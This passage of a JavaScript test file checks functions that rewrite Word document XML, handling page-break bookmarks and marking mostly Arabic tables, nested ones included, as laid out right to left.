    assert.equal(pageBreaks(xml), `${p('Q')}${p('Key 1', '<w:pPr><w:pageBreakBefore /></w:pPr>')}`
      + `<w:p><w:r><w:br w:type="page" /></w:r></w:p>${table}${p('after')}`);
  });

  test('other bookmarks, text that names ours, and a file with none are left as they are', () => {
    const xml = `<w:bookmarkStart w:id="2" w:name="answers" />${p(`${PAGE_BREAK_BOOKMARK}0 &lt;w:bookmarkStart&gt;`)}`
      + '<w:bookmarkEnd w:id="2" />';
    assert.equal(pageBreaks(xml), xml);
  });
});

describe('rightToLeftTables', () => {
  const cell = (text, rtl) => `<w:tc><w:p>${rtl ? '<w:pPr><w:bidi /></w:pPr>' : ''}<w:r><w:t>${text}</w:t></w:r></w:p></w:tc>`;
  const table = (cells) => `<w:tbl><w:tblPr><w:tblStyle w:val="Table" /><w:tblW w:type="pct" w:w="5000" /></w:tblPr>`
    + `<w:tr>${cells.join('')}</w:tr></w:tbl>`;

  test('a table whose paragraphs are mostly right to left is laid out right to left, after its style', () => {
    const xml = table([cell('النواة', true), cell('ATP', false), cell('الغشاء', true)]);
    assert.equal(rightToLeftTables(xml), xml.replace('<w:tblStyle w:val="Table" />', '<w:tblStyle w:val="Table" /><w:bidiVisual />'));
  });

  test('a left-to-right table, half and half, or one with no text is left as it is', () => {
    for (const xml of [table([cell('Nucleus', false)]), table([cell('النواة', true), cell('ATP', false)]), table([])]) {
      assert.equal(rightToLeftTables(xml), xml);
    }
  });

  test('a table nested in another is judged on its own paragraphs, and so is its parent', () => {
    const inner = table([cell('النواة', true), cell('الغشاء', true), cell('الخلية', true)]);
    const outer = `<w:tbl><w:tblPr><w:tblStyle w:val="Table" /></w:tblPr><w:tr><w:tc><w:p><w:r><w:t>Cell</w:t></w:r></w:p>`
      + `${inner}<w:p><w:r><w:t>Parts</w:t></w:r></w:p></w:tc></w:tr></w:tbl>`;
    const out = rightToLeftTables(outer);
    assert.equal((out.match(/<w:bidiVisual \/>/g) || []).length, 1);
    assert.ok(out.startsWith('<w:tbl><w:tblPr><w:tblStyle w:val="Table" /></w:tblPr>'), 'the English parent stays left to right');
  });

  test('each table is judged on its own; a cell\'s text can\'t open a table', () => {
    const arabic = table([cell('النواة', true)]);
    const english = table([cell('&lt;w:tbl&gt; Nucleus', false)]);
    const out = rightToLeftTables(`<w:body>${english}${arabic}</w:body>`);
    assert.equal((out.match(/<w:bidiVisual \/>/g) || []).length, 1);
    assert.ok(out.indexOf('<w:bidiVisual />') > out.indexOf('النواة') - 200 && out.startsWith(`<w:body>${english}`));
  });
});
